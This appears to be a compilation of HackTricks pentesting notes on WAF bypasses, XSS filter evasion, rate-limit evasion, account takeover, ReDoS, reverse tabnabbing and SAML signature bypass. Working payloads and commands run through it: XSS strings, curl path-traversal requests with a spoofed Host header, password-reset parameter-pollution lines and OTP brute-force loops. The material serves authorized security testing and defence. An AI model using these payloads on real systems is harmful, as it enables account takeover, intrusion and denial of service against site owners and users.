Suppose an attacker can frame a page that is not protected by `X-Frame-Options` or CSP `frame-ancestors`, and that page contains a nested iframe. Cross-origin scripts cannot read the nested document, but browser cross-origin interfaces expose limited `Window` and `Location` access: `window.frames` can be read and a referenced window's location can be written. This behavior can become a data-exposure primitive when the nested document receives sensitive data through `postMessage(..., "*")`. If the attacker navigates the intended receiving frame to an attacker-controlled origin before the message is sent, the wildcard `targetOrigin` allows the replacement document to receive the message. Both MDN and OWASP recommend specifying the exact expected origin rather than `*` whenever possible. The same underlying race can involve a child, parent, or opener window when the attacker retains a window reference and the browser permits that particular cross-origin navigation. The critical conditions are control of the navigation timing and a sender that uses a wildcard or otherwise incorrect `targetOrigin`. The following proof-of-concept structure is adapted from a Google VRP write-up. Frame …

> Source: HackTricks

---

## Malformed Header

[This research](https://rafa.hashnode.dev/exploiting-http-parsers-inconsistencies) mentions that it was possible to bypass AWS WAF rules applied over HTTP headers by sending a "malformed" header that wasn't properly parsed by AWS but it was by the backend server. For example, sending the following request with a SQL injection in the header X-Query:

```http
GET / HTTP/1.1\r\n Host: target.com\r\n X-Query: Value\r\n \t' or '1'='1' -- \r\n Connection: close\r\n \r\n
```

It was possible to bypass AWS WAF because it wouldn't understand that the next line is part of the value of the header while the NODEJS server did (this was fixed).

> Source: HackTricks

---

## Path Confusion

[**In this post**](https://blog.sicuranext.com/modsecurity-path-confusion-bugs-bypass/) is explained that ModSecurity v3 (until 3.0.12), **improperly implemented the `REQUEST_FILENAME`** variable which was supposed to contain the accessed path (until the start of the parameters). This is because it performed an URL decode to get the path.\ Therefore, a request like `http://example.com/foo%3f';alert(1);foo=` in mod security will suppose that the path is just `/foo` because `%3f` is transformed into `?` ending the URL path, but actually the path that a server will receive will be `/foo%3f';alert(1);foo=`. The variables `REQUEST_BASENAME` and `PATH_INFO` were also affected by this bug. Something similar ocurred in version 2 of Mod Security that allowed to bypass a protection that prevented user accessing files with specific extensions related to backup files (such as `.bak`) simply by sending the dot URL encoded in `%2e`, for example: `https://example.com/backup%2ebak`.

> Source: HackTricks

---

## **Flask**

| Nginx Version | **Flask Bypass Characters** | | ------------- | -------------------------------------------------------------- | | 1.22.0 | `\x85`, `\xA0` | | 1.21.6 | `\x85`, `\xA0` | | 1.20.2 | `\x85`, `\xA0`, `\x1F`, `\x1E`, `\x1D`, `\x1C`, `\x0C`, `\x0B` | | 1.18.0 | `\x85`, `\xA0`, `\x1F`, `\x1E`, `\x1D`, `\x1C`, `\x0C`, `\x0B` | | 1.16.1 | `\x85`, `\xA0`, `\x1F`, `\x1E`, `\x1D`, `\x1C`, `\x0C`, `\x0B` |

> Source: HackTricks

---

## **NodeJS - Express**

| Nginx Version | **Node.js Bypass Characters** | | ------------- | ----------------------------- | | 1.22.0 | `\xA0` | | 1.21.6 | `\xA0` | | 1.20.2 | `\xA0`, `\x09`, `\x0C` | | 1.18.0 | `\xA0`, `\x09`, `\x0C` | | 1.16.1 | `\xA0`, `\x09`, `\x0C` |

> Source: HackTricks

---

## **PHP-FPM**

Nginx FPM configuration:

```plaintext
location = /admin.php { deny all; } location ~ \.php$ { include snippets/fastcgi-php.conf; fastcgi_pass unix:/run/php/php8.1-fpm.sock; }
```

Nginx is configured to block access to `/admin.php` but it's possible to bypass this by accessing `/admin.php/index.php`.

> Source: HackTricks

---

## **Spring Boot**

| Nginx Version | **Spring Boot Bypass Characters** | | ------------- | --------------------------------- | | 1.22.0 | `;` | | 1.21.6 | `;` | | 1.20.2 | `\x09`, `;` | | 1.18.0 | `\x09`, `;` | | 1.16.1 | `\x09`, `;` |

> Source: HackTricks

---

## Bypass Contextual WAFs with encodings <a href="#ip-rotation" id="ip-rotation"></a>

As described in [**this blog post**](https://0x999.net/blog/exploring-javascript-events-bypassing-wafs-via-character-normalization#bypassing-web-application-firewalls-via-character-normalization), contextual WAFs can sometimes be bypassed by exploiting differences between how the WAF and the application normalize user input. For example, in the post it's mentioned that **Akamai URL decoded a user input 10 times**. Therefore something like `<input/%2525252525252525253e/onfocus` will be seen by Akamai as `<input/>/onfocus` which **might think that it's ok as the tag is closed**. However, as long as the application doesn't URL decode the input 10 times, the victim will see something like `<input/%25252525252525253e/onfocus` which is **still valid for a XSS attack**. This can **hide payloads in encoded components** that the WAF decodes differently from the application or browser. Moreover, this can be done not only with URL encoded payloads but also with other encodings such as unicode, hex, octal... In the post the following final bypasses are suggested: - Akamai:`akamai.com/?x=<x/%u003e/tabindex=1 autofocus/onfocus=x=self;x['ale'%2b'rt'](999)>` - …

> Source: HackTricks

---

## Obfuscation <a href="#ip-rotation" id="ip-rotation"></a>

```bash
# IIS, ASP Clasic <%s%cr%u0131pt> == <script> # Path blacklist bypass - Tomcat /path1/path2/ == ;/path1;foo/path2;bar/;
```

> Source: HackTricks

---

## Regex Bypasses

Different techniques can be used to bypass the regex filters on the firewalls. Examples include alternating case, adding line breaks, and encoding payloads. Resources for the various bypasses can be found at [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/XSS%20Injection/README.md#filter-bypass-and-exotic-payloads) and [OWASP](https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html). The examples below were pulled from [this article](https://medium.com/@allypetitt/5-ways-i-bypassed-your-web-application-firewall-waf-43852a43a1c2). ```bash <sCrIpT>alert(XSS)</sCriPt> #changing the case of the tag <<script>alert(XSS)</script> #prepending an additional "<" <script>alert(XSS) // #removing the closing tag <script>alert`XSS`</script> #using backticks instead of parenetheses java%0ascript:alert(1) #using encoded newline characters <iframe src=http://malicous.com < #double open angle brackets <STYLE>.classname{background-image:url("javascript:alert(XSS)");}</STYLE> #uncommon tags <img/src=1/onerror=alert(0)> #bypass space filter by using / where a space is expected <a aa aaa aaaa aaaaa aaaaaa aaaaaaa aaaaaaaa aaaaaaaaaa …
```

> Source: HackTricks

---

## Request Size Limits

Commonly WAFs have a certain length limit of requests to check and if a POST/PUT/PATCH request is over it, the WAF won't check the request. - For AWS WAF, you can [**check the documentation**](https://docs.aws.amazon.com/waf/latest/developerguide/limits.html)**:** <table data-header-hidden><thead><tr><th width="687"></th><th></th></tr></thead><tbody><tr><td>Maximum size of a web request body that can be inspected for Application Load Balancer and AWS AppSync protections</td><td>8 KB</td></tr><tr><td>Maximum size of a web request body that can be inspected for CloudFront, API Gateway, Amazon Cognito, App Runner, and Verified Access protections**</td><td>64 KB</td></tr></tbody></table> - From [**Azure docs**](https://learn.microsoft.com/en-us/azure/web-application-firewall/ag/application-gateway-waf-request-size-limits)**:** Older Web Application Firewalls with Core Rule Set 3.1 (or lower) allow messages larger than **128 KB** by turning off request body inspection, but these messages won't be checked for vulnerabilities. For newer versions (Core Rule Set 3.2 or newer), the same can be done by disabling the maximum request body limit. When a request exceeds the size limit: If …

> Source: HackTricks

---

## Static assets inspection gaps (.js GETs)

Some CDN/WAF stacks apply weak or no content inspection to GET requests for static assets (for example paths ending with `.js`), while still applying global rules like rate limiting and IP reputation. Combined with auto-caching of static extensions, this can be abused to deliver or seed malicious variants that affect subsequent HTML responses. Practical use cases: - Send payloads in untrusted headers (e.g., `User-Agent`) on a GET to a `.js` path to avoid content inspection, then immediately request the main HTML to influence the cached variant. - Use a fresh/clean IP; once an IP is flagged, routing changes can make the technique unreliable. - In Burp Repeater, use "Send group in parallel" (single-packet style) to race the two requests (`.js` then HTML) through the same front-end path. This pairs well with header-reflection cache poisoning. See: - [How I found a 0-Click Account takeover in a public BBP and leveraged it to access Admin-Level functionalities](https://hesar101.github.io/posts/How-I-found-a-0-Click-Account-takeover-in-a-public-BBP-and-leveraged-It-to-access-Admin-Level-functionalities/)

> Source: HackTricks

---

## Example <a href="#example" id="example"></a>

```bash
# under the NFKD normalization algorithm, the characters on the left translate # to the XSS payload on the right ＜img src⁼p onerror⁼＇prompt⁽1⁾＇﹥ --> ＜img src=p onerror='prompt(1)'>
```

> Source: HackTricks

---

## Exploitable patterns

- **Duplicate parameter precedence mismatch**: if the WAF uses the last `boundary=` but the backend uses the first one, the WAF can parse an empty body while the backend parses the attacker-controlled parts. - **Fail-open parser errors**: if malformed headers or invalid octets make the WAF parser error and the request is still forwarded, inspection is effectively disabled. - **Per-part charset decoding gaps**: if the backend honors `Content-Type: text/plain; charset=utf16le` (or `ucs2`) inside a multipart part while the WAF scans raw bytes, blocked markers such as `:constructor` can be hidden in the encoded body. `busboy`, for example, maps `utf16le` / `ucs2` to a UTF-16 decoder. - **Duplicate multipart sub-headers**: duplicated `Content-Type` headers inside the same part can create a second precedence mismatch where the WAF sees `charset=utf8` but the backend honors the first `charset=utf16le`. - **Boundary termination quirks**: if the WAF accepts `--boundary-- ` as the final marker but the backend rejects the trailing whitespace, the WAF stops scanning too early and the backend keeps parsing later parts.

> Source: HackTricks

---

## High-value parser differential checks

- **Top-level `Content-Type` parsing**: duplicate `boundary=` parameters, quoted vs unquoted values, spaces, escapes, RFC 5987 parameters, multiple `Content-Type` headers, case sensitivity, invalid/non-UTF8 bytes. - **Multipart framing**: garbage before/after the first boundary, `\r\n` vs `\n`, large body handling, duplicate field names, malformed closing markers such as ``--boundary-- ``. - **Per-part headers**: duplicate `Content-Type`, `Content-Disposition` quirks (`filename`, `filename*=`), per-part charsets such as `utf16le` / `ucs2`, duplicate sub-headers, `Content-Transfer-Encoding`.

> Source: HackTricks

---

## Prefix exemptions become routing keys

Authentication allowlists based on lexical prefix checks are especially exploitable across this boundary. If the gate exempts every raw path satisfying `startsWith("/api/auth/public/")`, traversal appended after that prefix can retain the exemption while normalization selects an unrelated protected handler:

```text
raw: /api/auth/public/../../../proxy/internal/admin policy: startsWith("/api/auth/public/") -> exempt normalized: /proxy/internal/admin -> protected upstream
```

Preserve the path bytes during testing because HTTP clients may remove dot segments before sending the request:

```bash
curl -sk --path-as-is \ 'https://target/api/auth/public/../../../proxy/internal/admin'
```

Also audit the service-extraction grammar itself. A regex such as `[a-z]+` does not recognize legitimate identifiers containing hyphens, so the authorization backend may receive an empty/default service while routing still reaches the hyphenated application.

> Source: HackTricks

---

## Trusted-host metadata as a second bypass

After reaching an internal-only upstream, inspect how it determines the caller. A loopback service always sees the reverse proxy as its TCP peer; if it then treats client-influenced `Host` or `X-Forwarded-Host` as proof of local origin, an external request with `Host: 127.0.0.1` may satisfy the trusted-host check. This applies when the proxy rebuilds the forwarded header from the incoming Host value rather than a fixed, authenticated service identity.

```bash
curl -sk --path-as-is \ 'https://target/api/auth/public/../../../proxy/internal/admin' \ -H 'Host: 127.0.0.1'
```

A compact review workflow is to log and compare the original URI, normalized URI, extracted authorization target, selected upstream, socket peer, and every forwarded identity header for the same request; test direct and traversal variants with no-permission and unauthenticated sessions. Fixes should canonicalize once before both authorization and routing, use exact route/method allowlist entries, validate the complete service-name grammar, and authenticate proxy-to-service identity instead of trusting client-derived host metadata. When this bypass exposes a dangerous internal handler, assess the reached primitive …

> Source: HackTricks

---

## Shape Burp's server-facing connection

… in visible. - **Brute force:** replay selected requests with different TLS protocol/cipher combinations and flag response differences. This identifies cipher-sensitive scoring, not a universal bypass. The extension selects Burp's **Use custom protocols and ciphers** setting and brute-force mode changes network settings while it runs; do not run it concurrently with unrelated active scans. Cipher shaping also does **not** reproduce every byte of a real browser handshake, so extension order, supported groups, ALPN, timing, HTTP semantics, or behavioral telemetry may still reveal the proxy.

> Source: HackTricks

---

## Exploring Similar Endpoints

During an authorized test, compare variations of the protected endpoint, such as `/api/v3/sign-up`, `/Sign-up`, `/SignUp`, `/signup`, `/api/v1/sign-up`, and `/api/sign-up`. A bypass here normally indicates that canonicalization or routing happens after the rate-limit decision.

> Source: HackTricks

---

## Incorporating Blank Characters in Code or Parameters

Test whether the limiter and application normalize delimiters differently. Candidates include a NUL (`%00`), CRLF (`%0d%0a`), CR (`%0d`), LF (`%0a`), horizontal tab (`%09`), form feed (`%0c`), and space (`%20`). For example, `code=1234%0a` may produce a different limiter key even if the application later trims the newline. `%0d%0a` is a two-character line break, not a blank byte; malformed control characters can also be rejected by proxies before reaching the application.

> Source: HackTricks

---

## Manipulating IP Origin via Headers

Test which signal the application uses as the client IP. Spoofable headers matter only when a trusted proxy or the application accepts them from an untrusted client; a secure edge should overwrite them and trust forwarded values only from known proxy hops. Candidate headers include `X-Originating-IP`, `X-Forwarded-For`, `X-Remote-IP`, `X-Remote-Addr`, `X-Client-IP`, `X-Host`, and `X-Forwarded-Host`, including duplicate `X-Forwarded-For` fields. Loopback values are shown for parser testing but can activate separate trust paths, so use controlled addresses first.

```bash
X-Originating-IP: 127.0.0.1 X-Forwarded-For: 127.0.0.1 X-Remote-IP: 127.0.0.1 X-Remote-Addr: 127.0.0.1 X-Client-IP: 127.0.0.1 X-Host: 127.0.0.1 X-Forwarded-Host: 127.0.0.1 # Double X-Forwarded-For header example X-Forwarded-For: X-Forwarded-For: 127.0.0.1
```

> Source: HackTricks

---

## Upgrading to WebSockets / gRPC streaming after the handshake

Some edge products inspect the initial WebSocket upgrade request but not the messages inside the established connection. Cloudflare documents this limitation for its WAF; an application-level WebSocket limiter may still inspect and throttle every message. gRPC behavior depends on the proxy and application and must be tested separately. Practical workflow:

```bash
# Flood 1,000 OTP guesses through a single WebSocket connection seq -w 000000 000999 | websocat -n ws://target.tld/api/verify-ws # gRPC streaming: send multiple Verify requests in one stream grpcurl -d @ -plaintext target.tld:50051 service.VerifyOTP/Stream <<'EOF' { "code": "111111" } { "code": "222222" } { "code": "333333" } EOF
```

If the same authorized login or OTP operation is exposed through HTTP and WebSocket/gRPC variants, compare whether every message consumes the same logical quota.

> Source: HackTricks

---

## Rate Limit Bypass — Tools

- [**https://github.com/Hashtag-AMIN/hashtag-fuzz**](https://github.com/Hashtag-AMIN/hashtag-fuzz): Fuzzing tool that supports header randomisation, chunked word-lists and round-robin proxy rotation. - [**https://github.com/ustayready/fireprox**](https://github.com/ustayready/fireprox): Creates AWS API Gateway endpoints that can be used to evaluate source-IP-based throttling in an authorized environment; usage incurs AWS resources and costs. - **Burp Suite – IPRotate + extension**: Uses a pool of SOCKS/HTTP proxies (or AWS API Gateway) to rotate the source IP transparently during *Intruder* and *Turbo Intruder* attacks. - **Turbo Intruder (BApp)**: High-performance attack engine supporting HTTP/2 multiplexing; tune `requestsPerConnection` to 100-1000 to collapse hundreds of requests into a single connection.

> Source: HackTricks

---

## Account Takeover via JWT <a href="#account-takeover-via-jwt" id="account-takeover-via-jwt"></a>

JSON Web Tokens may be used to authenticate a user. - Edit the JWT with another User ID / Email - Check for weak JWT signature

> Source: HackTricks

---

## Password Reset Via Email Parameter <a href="#password-reset-via-email-parameter" id="password-reset-via-email-parameter"></a>

```bash
# parameter pollution email=victim@mail.com&email=hacker@mail.com # array of emails {"email":["victim@mail.com","hacker@mail.com"]} # carbon copy email=victim@mail.com%0A%0Dcc:hacker@mail.com email=victim@mail.com%0A%0Dbcc:hacker@mail.com # separator email=victim@mail.com,hacker@mail.com email=victim@mail.com%20hacker@mail.com email=victim@mail.com|hacker@mail.com
```

> Source: HackTricks

---

## Weak Password Reset Token <a href="#weak-password-reset-token" id="weak-password-reset-token"></a>

The password reset token should be randomly generated and unique every time.\ Try to determine if the token expire or if it’s always the same, in some cases the generation algorithm is weak and can be guessed. The following variables might be used by the algorithm. - Timestamp - UserID - Email of User - Firstname and Lastname - Date of Birth - Cryptography - Number only - Small token sequence ( characters between \[A-Z,a-z,0-9]) - Token reuse - Token expiration date

> Source: HackTricks

---

## Account Pre‑Hijacking Techniques (before the victim signs up)

A powerful class of issues occurs when an attacker performs actions on the victim’s email before the victim creates their account, then regains access later. Key techniques to test (adapt to the target’s flows): - Classic–Federated Merge - Attacker: registers a classic account with victim email and sets a password - Victim: later signs up with SSO (same email) - Insecure merges may leave both parties logged in or resurrect the attacker’s access - Unexpired Session Identifier - Attacker: creates account and holds a long‑lived session (don’t log out) - Victim: recovers/sets password and uses the account - Test if old sessions stay valid after reset or MFA enablement - Trojan Identifier - Attacker: adds a secondary identifier to the pre‑created account (phone, additional email, or links attacker’s IdP) - Victim: resets password; attacker later uses the trojan identifier to reset/login - Unexpired Email Change - Attacker: initiates email‑change to attacker mail and withholds confirmation - Victim: recovers the account and starts using it - Attacker: later completes the pending email‑change to steal the account - Non‑Verifying IdP - Attacker: uses an IdP that does not verify email …

> Source: HackTricks

---

## Change Email

After registration, try changing the email address and verify that ownership of the new address is validated before it becomes trusted.

> Source: HackTricks

---

## More Checks

- Check if you can use **disposable emails** (mailinator, yopmail, 1secmail, etc.) or bypass the blocklist with subaddressing like `victim+mailinator@gmail.com` - **Long** **password** (>200) leads to **DoS** - **Check rate limits on account creation** - Use username@**burp_collab**.net and analyze the **callback** - If phone number verification is used, check phone parsing/injection edge cases

> Source: HackTricks

---

## Password Policy

When creating a user, check whether the password policy permits weak passwords. If it does, assess whether credential brute force is also insufficiently rate-limited.

> Source: HackTricks

---

## SQL Injection

[**Check this page**](sql-injection/index.html#insert-statement) for techniques to test **SQL injection** in registration forms, including account-takeover and data-extraction paths.

> Source: HackTricks

---

## Username Enumeration

Check if you can figure out when a username has already been registered inside the application. - Different error messages or HTTP status codes - Timing differences (existing user may trigger lookup to IdP/DB) - Registration form autofill of profile data for known emails - Check team/invite flows: entering an email may reveal whether an account exists

> Source: HackTricks

---

## Registration-as-Reset (Upsert on Existing Email)

Some signup handlers perform an upsert when the provided email already exists. If the endpoint accepts a minimal body with an email and password and does not enforce ownership verification, sending the victim's email will overwrite their password pre-auth. - Discovery: harvest endpoint names from bundled JS (or mobile app traffic), then fuzz base paths like /parents/application/v4/admin/FUZZ using ffuf/dirsearch. - Method hints: a GET returning messages like "Only POST request is allowed." often indicates the correct verb and that a JSON body is expected. - Minimal body observed in the wild:

```json
{"email":"victim@example.com","password":"New@12345"}
```

Example PoC:

```http
POST /parents/application/v4/admin/doRegistrationEntries HTTP/1.1 Host: www.target.tld Content-Type: application/json {"email":"victim@example.com","password":"New@12345"}
```

Impact: Full Account Takeover (ATO) without any reset token, OTP, or email verification.

> Source: HackTricks

---

## Weak Email/Phone Verification (OTP/Magic Link)

Registration flows often verify ownership via a numeric OTP or a magic-link token. Typical flaws: - Guessable or short OTP (4–6 digits) with no effective rate limiting or IP/device tracking. Try parallel guesses and header/IP rotation. - OTP reuse across actions or accounts, or not bound to the specific user/action (e.g., same code works for login and signup, or works after email is changed). - Multi-value smuggling: some backends accept multiple codes and verify if any matches. Try: - `code=000000&code=123456` - JSON arrays: `{"code":["000000","123456"]}` - Mixed parameter names: `otp=000000&one_time_code=123456` - Comma/pipe separated values: `code=000000,123456` or `code=000000|123456` - Response oracle: distinguish wrong vs expired vs wrong-user codes by status/message/body length. - Tokens not invalidated after success or after password/email change. - Verification token not tied to user agent/IP allowing cross-origin completion from attacker-controlled pages. Bruteforcing example with ffuf against a JSON OTP endpoint: ```bash ffuf -w <wordlist_of_codes> -u https://target.tld/api/verify -X POST \ -H 'Content-Type: application/json' \ -d …
```

> Source: HackTricks

---

## Regular Expression Denial of Service - ReDoS

A **Regular Expression Denial of Service (ReDoS)** occurs when attacker-controlled input drives a vulnerable regular-expression engine into excessive computation. Ambiguous nested quantifiers or overlapping alternatives can make a backtracking engine explore exponentially or polynomially many paths, consuming a worker thread or event loop for a long time.

> Source: HackTricks

---

## Evil Regexes <a href="#evil-regexes" id="evil-regexes"></a>

An "evil regex" is a pattern that performs excessive work on a crafted input. Common warning signs include a repeated group containing another repetition or overlapping alternatives. - (a+)+ - ([a-zA-Z]+)\* - (a|aa)+ - (a|a?)+ - (.*a){x} for x > 10 All those are vulnerable to the input `aaaaaaaaaaaaaaaaaaaaaaaa!`.

> Source: HackTricks

---

## Practical recipe to build PoCs

Most catastrophic cases follow this shape: - Prefix that gets you into the vulnerable subpattern (optional). - Long run of a character that causes ambiguous matches inside nested/overlapping quantifiers (e.g., many `a`, `_`, or spaces). - A final character that forces overall failure so the engine must backtrack through all possibilities (often a character that won’t match the last token, like `!`). Minimal examples: - `(a+)+$` vs input `"a"*N + "!"` - `\w*_*\w*$` vs input `"v" + "_"*N + "!"` Increase N and observe super‑linear growth.

> Source: HackTricks

---

## Quick timing harness (Python)

```python
import re, time pat = re.compile(r'(\w*_)\w*$') for n in [2**k for k in range(8, 15)]: s = 'v' + '_'*n + '!' t0=time.time(); pat.search(s); dt=time.time()-t0 print(n, f"{dt:.3f}s")
```

> Source: HackTricks

---

## Language and Engine Notes

- JavaScript (browser/Node): Built-in `RegExp` can backtrack and becomes a ReDoS sink when a vulnerable pattern processes attacker-influenced input. - Python: `re` is backtracking. Long ambiguous runs plus a failing tail often yield catastrophic backtracking. - Java: `java.util.regex` is backtracking. If you only control input, look for endpoints using complex validators; if you control patterns (e.g., stored rules), ReDoS is usually trivial. - Engines such as **RE2/RE2J/RE2JS** or the **Rust regex** crate avoid catastrophic backtracking for supported syntax. Resource exhaustion can still arise from huge inputs, patterns, captures, or surrounding application logic.

> Source: HackTricks

---

## ReDoS Controlling Input and Regex

The following are **ReDoS** examples where you **control** both the **input** and the **regex**:

```javascript
function check_time_regexp(regexp, text) { var t0 = new Date().getTime() new RegExp(regexp).test(text) var t1 = new Date().getTime() console.log("Regexp " + regexp + " took " + (t1 - t0) + " milliseconds.") } // These payloads work because the input has many "a" characters ;[ // "((a+)+)+$", //Eternal, // "(a?){100}$", //Eternal "(a|a?)+$", "(\\w*)+$", //Generic "(a*)+$", "(.*a){100}$", "([a-zA-Z]+)*$", //Generic "(a+)*$", ].forEach((regexp) => check_time_regexp(regexp, "aaaaaaaaaaaaaaaaaaaaaaaaaa!")) /* Regexp (a|a?)+$ took 5076 milliseconds. Regexp (\w*)+$ took 3198 milliseconds. Regexp (a*)+$ took 3281 milliseconds. Regexp (.*a){100}$ took 1436 milliseconds. Regexp ([a-zA-Z]+)*$ took 773 milliseconds. Regexp (a+)*$ took 723 milliseconds. */
```

> Source: HackTricks

---

## Engine behavior and exploitability

- Widely used engines such as PCRE, Java `java.util.regex`, Python `re`, and JavaScript `RegExp` use backtracking for relevant pattern features. Crafted inputs that create many overlapping ways to match a subpattern can force exponential or high-polynomial work. - Some engines/libraries are designed to be **ReDoS-resilient** by construction (no backtracking), e.g. **RE2** and ports based on finite automata that provide worst‑case linear time; using them for untrusted input removes the backtracking DoS primitive. See the references at the end for details.

> Source: HackTricks

---

## Regular Expression Denial of Service - ReDoS — Tools

- `regexploit` detects vulnerable regexes and generates candidate inputs. - Find vulnerable regexes and auto‑generate evil inputs. Examples: - `pip install regexploit` - Analyze one pattern interactively: `regexploit` - Scan Python/JS code for regexes: `regexploit-py path/` and `regexploit-js path/` - The Devina ReDoS checker provides an interactive pattern check. - `vuln-regex-detector` extracts regexes from projects, detects candidates, and validates them in the target language. - End‑to‑end pipeline to extract regexes from a project, detect vulnerable ones, and validate PoCs in the target language. Useful for hunting through large codebases. - `redos-detector` is a JavaScript library/CLI that analyzes backtracking behavior. - Simple CLI/JS library that reasons about backtracking to report if a pattern is safe. > Tip: When you only control input, generate strings with doubling lengths (e.g., 2^k characters) and track latency. Exponential growth strongly indicates a viable ReDoS.

> Source: HackTricks

---

## Reverse Tab Nabbing — Description

If an attacker controls the `href` of a link opened with `target="_blank"` and the new page receives an opener reference, the attacker-controlled page can navigate the original tab through `window.opener`. Explicit `rel="opener"` requests that relationship. Current HTML behavior gives `_blank` links implicit `noopener` in modern browsers, but older browsers, embedded webviews, `window.open()` calls, or explicit `opener` can still expose it. A regular way to abuse this behaviour would be to **change the location of the original web** via `window.opener.location = https://attacker.com/victim.html` to a web controlled by the attacker that **looks like the original one**, so it can **imitate** the **login** **form** of the original website and ask for credentials to the user. Cross-origin policy does not give the malicious page arbitrary DOM or JavaScript access to the opener. It exposes only the limited cross-origin `WindowProxy` surface, whose most important tabnabbing capability is navigation of the opener.

> Source: HackTricks

---

## Accessible properties <a href="#accessible-properties" id="accessible-properties"></a>

In the scenario where a **cross-origin** access occurs (access across different domains), the properties of the **window** JavaScript class instance, referred to by the **opener** JavaScript object reference, that can be accessed by a malicious site are limited to the following: - **`opener.closed`**: This property is accessed to determine if a window has been closed, returning a boolean value. - **`opener.frames`**: Returns a window proxy for the opener's frame hierarchy; it does not expose cross-origin iframe DOM elements. - **`opener.length`**: Returns the number of child browsing contexts (frames). - **`opener.opener`**: A reference to the window that opened the current window can be obtained through this property. - **`opener.parent`**: This property returns the parent window of the current window. - **`opener.self`**: Access to the current window itself is provided by this property. - **`opener.top`**: This property returns the topmost browser window. When the documents are same-origin, normal same-origin `Window` access applies.

> Source: HackTricks

---

## Examples <a href="#examples" id="examples"></a>

Create the following pages in a folder and run a web server with `python3 -m http.server`\ Then access `http://127.0.0.1:8000/vulnerable.html`, click the link, and observe that the original tab's URL changes.

```
html:vulnerable.html <!DOCTYPE html> <html> <body> <h1>Victim Site</h1> <a href="http://127.0.0.1:8000/malicious.html" target="_blank" rel="opener">Controlled by the attacker</a> </body> </html>
```

```
html:malicious.html <!DOCTYPE html> <html> <body> <script> window.opener.location = "http://127.0.0.1:8000/malicious_redir.html"; </script> </body> </html>
```

```
html:malicious_redir.html <!DOCTYPE html> <html> <body> <h1>New Malicious Site</h1> </body> </html>
```

> Source: HackTricks

---

## Prevention

Use `rel="noopener"` (and `noreferrer` when referrer suppression is also desired), avoid explicit `opener`, and null the opener for script-created windows where appropriate. OWASP's HTML5 cheat sheet documents these defenses.

> Source: HackTricks

---

## Basic Information

The first part of the referenced SAML testing methodology covers request collection, decoding, and baseline validation checks that should precede the attacks on this page.

> Source: HackTricks

---

## Certificate Faking <a href="#certificate-faking" id="certificate-faking"></a>

Certificate faking tests whether a **Service Provider (SP) verifies that a SAML message is signed** by a trusted Identity Provider (IdP). Sign the SAML Response or Assertion with a **self-signed certificate** to determine whether the SP validates the certificate trust relationship.

> Source: HackTricks

---

## Fail-open SAML verification in unconfigured SSO handlers

Some products keep the **SAML authentication endpoint reachable even when SSO was never configured**. If a constructor or config-loading error leaves security fields at language defaults such as `""` or `false`, the unconfigured path can become **less secure** than the configured one. The same failure can occur after SAML is enabled when verification is conditional on nullable trust material, for example `if (verificationCertificate != null) verify(response)`. A missing certificate must disable authentication or hard-fail the request; it must never route parsed attacker input directly to identity extraction. SolarWinds Web Help Desk 2026.1 and earlier demonstrated this pattern in CVE-2026-28323, while a second branch accepted absent signatures even when a certificate was configured.

> Source: HackTricks

---

## End-to-end forged-response workflow

Once signature enforcement fails, test a schema-valid response whose selected assertion contains the target local identity in `Subject/NameID`. Prefer a known existing account and confirm authorization on a protected resource: auto-provisioning an unknown `NameID` may yield a session that is authenticated-looking but unusable. A stateful ACS may still require cookies or anti-CSRF fields. A reliable test client should preserve the full browser-side state and discover dynamic values instead of hard-coding them:

```text
GET login page -> retain session cookie parse current form action and CSRF token build schema-valid Response with the target NameID and no Signature elements Base64-encode the XML as required by the HTTP-POST binding POST CSRF token + SAMLResponse with the same cookie jar request a protected page/API and verify the resolved identity and privileges
```

> Source: HackTricks

---

## Exploitation notes

Once verification is bypassed, a **schema-valid but unsigned** `SAMLResponse` containing `Status=Success`, at least one `Assertion`, and an attacker-chosen `NameID` may be enough to authenticate as an arbitrary existing federated user. Practical details to check: - Some implementations accept the **first assertion** that passes local checks and ignore the rest. - If local usernames are blocked but values containing `\` or `@` are allowed, target an existing **directory identity** such as `DOMAIN\Administrator` or `user@domain`. - The forged value still needs to survive **account-resolution / canonical-name** checks performed after SAML parsing. A recent example of this pattern is the Synology DS925+ SAML SSO bypass documented by Chanze Lee.

> Source: HackTricks

---

## Pre-verification XML-signature preprocessing and length oracles

Do not assume that an invalid signature keeps attacker-controlled XML away from dangerous code. XML signatures require the referenced content to be **canonicalized before cryptographic verification**, so fields under `ds:SignedInfo` are parsed while still untrusted. In NetScaler's CVE-2026-8452, the exclusive-canonicalization field `ds:CanonicalizationMethod / ec:InclusiveNamespaces @ PrefixList` was copied into a fixed-size buffer without a sufficient bounds check. The resulting heap overwrite contained attacker-selected bytes; exploit addresses and heap layout remained firmware-specific, but an exploit for one build could still corrupt and crash another build. On NetScaler, reachability is **per Gateway/AAA virtual server and policy binding**, not simply per appliance. The relevant inbound surfaces are: - IdP role: signed `AuthnRequest` or `LogoutRequest` messages at `/saml/login` (`samlIdPProfile`). - SP role: a `SAMLResponse` assertion signature at `/cgi/samlauth` (`samlAction`).references)</sup> - IdP role: signed `AuthnRequest` or `LogoutRequest` messages at `/saml/login` (`samlIdPProfile`). - SP role: a `SAMLResponse` assertion signature at `/cgi/samlauth` (`samlAction`). …

> Source: HackTricks

---

## Non-destructive patch check with a control request

The [Bishop Fox detector](https://github.com/BishopFox/CVE-2026-8452-check) turns the patch's exact `PrefixList` limit into a behavioral oracle. It sends one fixed **575-byte** probe, which is above the fixed build's 512-byte maximum but below the observed corruption range, and then a **35-byte control** through the same route. | Request result | Interpretation | | --- | --- | | 575 bytes: `500 Internal Server Error 43549`; 35 bytes: a different response | Size check absent on the reached path (`VULNERABLE`) | | 575 bytes: `200 Malformed Assertion sent to Netscaler`; 35 bytes: a different response | Size check reached and present (`PATCHED`) | | Both lengths return the same response | Rejected before the size discriminator (`INCONCLUSIVE`, not patched) | The tool tries a structurally signed `AuthnRequest` at `/saml/login` first, then falls back to a `SAMLResponse` at `/cgi/samlauth`. The IdP request must contain a `Signature` block because an unsigned request produces the patched-looking malformed-assertion response on both vulnerable and fixed builds. Requiring the short control to behave differently also prevents false `PATCHED` results from settings such as …

> Source: HackTricks

---

## Scope and incident triage

Inventory SAML objects and their actual bindings before testing every active and standby VIP. A globally present `/saml/login` endpoint may still stop at `Matching policy not found` on one VIP while another VIP reaches the parser.

```bash
show authentication vserver show vpn vserver show authentication samlAction show authentication samlIdPProfile show ns runningConfig | grep -i saml show ns version
```

